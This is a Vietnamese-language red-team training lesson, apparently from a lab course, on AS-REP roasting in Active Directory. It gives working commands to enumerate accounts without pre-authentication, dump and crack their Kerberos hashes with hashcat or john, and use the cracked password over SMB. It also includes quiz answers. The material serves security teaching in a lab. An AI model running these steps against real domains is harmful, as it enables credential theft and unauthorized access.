# 4. AS-REP roasting

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu vì sao tài khoản tắt pre-authentication cho phép lấy hash không cần mật khẩu, và crack hash đó offline.

**Lab:** `RTA.LAB`. Có một tài khoản bị tắt pre-authentication. **Flag:** `RTA{asrep_khong_can_mat_khau}`

</div>

## Hiểu: cơ chế

Nhắc lại từ [bài nền tảng](/active-directory/nen-tang#chi-tiet-1-pre-authentication-cho-as-rep-roasting): bình thường, để xin TGT, bạn phải gửi một dấu thời gian mã hóa bằng hash mật khẩu của mình (*pre-authentication*). Đây là cách DC chắc rằng bạn biết mật khẩu *trước khi* trả về bất cứ thứ gì nhạy cảm.

Khi một tài khoản bị đặt cờ **`DONT_REQ_PREAUTH`** (trong `userAccountControl`), bước chứng minh đó bị bỏ. DC sẽ trả về AS-REP cho *bất kỳ ai hỏi*, và trong AS-REP có một phần (enc-part) được mã hóa bằng **hash mật khẩu của tài khoản đó**.

Kết quả: bạn — không cần tài khoản, không cần mật khẩu — xin được một mẩu dữ liệu mã bằng hash mật khẩu của nạn nhân, rồi mang về *crack offline*. DC coi đây là một yêu cầu hợp lệ và không có gì bất thường để báo động về phía "mật khẩu sai".

Vì sao tài khoản lại bị tắt pre-auth? Thường do tương thích với ứng dụng cũ/không phải Windows. Mỗi lần "tắt cho chạy được" là một tài khoản roastable.

## Làm

### Bước 1 — Tìm tài khoản tắt pre-auth

Nếu có một tài khoản domain (vd từ [spraying](/active-directory/spraying)), lọc theo bit UAC:

```bash
# Lọc tài khoản có cờ DONT_REQ_PREAUTH (bit 4194304)
nxc ldap 10.77.40.10 -u minh.pham -p 'Dongho2026' --asreproast asrep.txt
```

Hoặc nếu bạn *chưa có* tài khoản nào, vẫn thử được bằng một danh sách tên user (chính vì không cần pre-auth):

```bash
GetNPUsers.py rta.lab/ -no-pass -usersfile users.txt -dc-ip 10.77.40.10 \
  -format hashcat -outputfile asrep.txt
```

Giải thích:
- `-no-pass` — không cung cấp mật khẩu; đúng tinh thần "không cần biết mật khẩu".
- `-usersfile` — thử từng tên; tài khoản nào tắt pre-auth sẽ trả về hash.
- `-format hashcat` — xuất đúng định dạng để hashcat ăn.

Trên lab, tài khoản phòng kế toán bị tắt pre-auth, và bạn nhận được một dòng `$krb5asrep$...`.

### Bước 2 — Crack offline

```bash
# etype 23 (RC4) → hashcat mode 18200
hashcat -m 18200 asrep.txt wordlist.txt
# hoặc john:
john --format=krb5asrep --wordlist=wordlist.txt asrep.txt
```

Crack ra mật khẩu (trên lab: `sunshine1`). Giờ bạn có credential của tài khoản kế toán → đọc được share của họ.

### Bước 3 — Dùng credential

```bash
smbclient '//10.77.40.10/ketoan' -U 'RTA\lan.tran' --password='sunshine1' -c 'get flag.txt -'
```

Flag: `RTA{asrep_khong_can_mat_khau}`.

::: tip Targeted AS-REP roasting
Nếu bạn có quyền ghi `userAccountControl` của một tài khoản khác (qua [lạm dụng ACL](/active-directory/acl)), bạn có thể *tự bật* cờ `DONT_REQ_PREAUTH` cho nạn nhân, roast, rồi tắt lại. Đây là "targeted AS-REP roasting" — kết hợp hai kỹ thuật.
:::

## Chứng minh

Lấy `RTA{asrep_khong_can_mat_khau}`.

**Câu hỏi vì sao:** Vì sao AS-REP roasting làm được *mà không cần* bất kỳ tài khoản hợp lệ nào, trong khi [Kerberoasting](/active-directory/kerberoasting) thì cần?

::: details Đáp án
AS-REP roasting lạm dụng bước đầu tiên của Kerberos (AS-REQ/AS-REP). Với tài khoản tắt pre-auth, DC trả AS-REP *trước khi* xác thực, nên không cần bạn là ai. Kerberoasting lạm dụng bước thứ hai (TGS-REQ): để xin service ticket, bạn phải *đã có TGT*, tức đã xác thực bằng một tài khoản hợp lệ. Nói ngắn gọn: AS-REP roasting ở "cửa trước" chưa cần vé; Kerberoasting ở "cửa trong" cần vé gốc.
:::

::: warning Lưu ý Samba ở lab
Samba kiểm tra cờ tắt pre-auth khắt khe hơn Windows (ở cả tài khoản `krbtgt` và mặc định KDC), nên lab đã cấu hình sẵn để `lan.tran` roastable đúng như Windows. Trên Windows AD thật, chỉ cần bit `DONT_REQ_PREAUTH` trên chính tài khoản là đủ.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Cờ UAC nào khiến tài khoản "roastable" bằng AS-REP?</p>
<ul class="mcq-opts">
<li><code>TRUSTED_FOR_DELEGATION</code></li>
<li data-correct="true"><code>DONT_REQ_PREAUTH</code></li>
<li><code>PASSWD_NOTREQD</code></li>
<li><code>LOCKOUT</code></li>
</ul>
<div class="mcq-exp">

Tài khoản có cờ này nhận AS-REP mà không cần pre-auth → lấy hash crack offline.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Vì sao crack AS-REP diễn ra offline lại nguy hiểm cho phòng thủ?</p>
<ul class="mcq-opts">
<li data-correct="true">DC không hề hay biết — không log đăng nhập sai, không khóa; chỉ chặn được bằng mật khẩu mạnh</li>
<li>Vì nó làm sập DC</li>
<li>Vì nó lộ mật khẩu DC ngay lập tức</li>
<li>Vì nó tắt được Kerberos</li>
</ul>
<div class="mcq-exp">

Bạn thử hàng triệu mật khẩu/giây trên máy mình; phòng thủ gần như mù với bước crack.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Khác biệt điều kiện tiên quyết giữa AS-REP roasting và Kerberoasting?</p>
<ul class="mcq-opts">
<li>Không có khác biệt</li>
<li>AS-REP cần Domain Admin, Kerberoast không</li>
<li>Kerberoast không cần tài khoản, AS-REP thì cần</li>
<li data-correct="true">AS-REP không cần tài khoản nào; Kerberoast cần một tài khoản hợp lệ (phải có TGT)</li>
</ul>
<div class="mcq-exp">

AS-REP lạm dụng bước AS-REP (chưa cần vé); Kerberoast lạm dụng bước TGS-REQ (phải đã xác thực).

</div>
</div>

→ Tiếp theo: [5. Kerberoasting](/active-directory/kerberoasting)
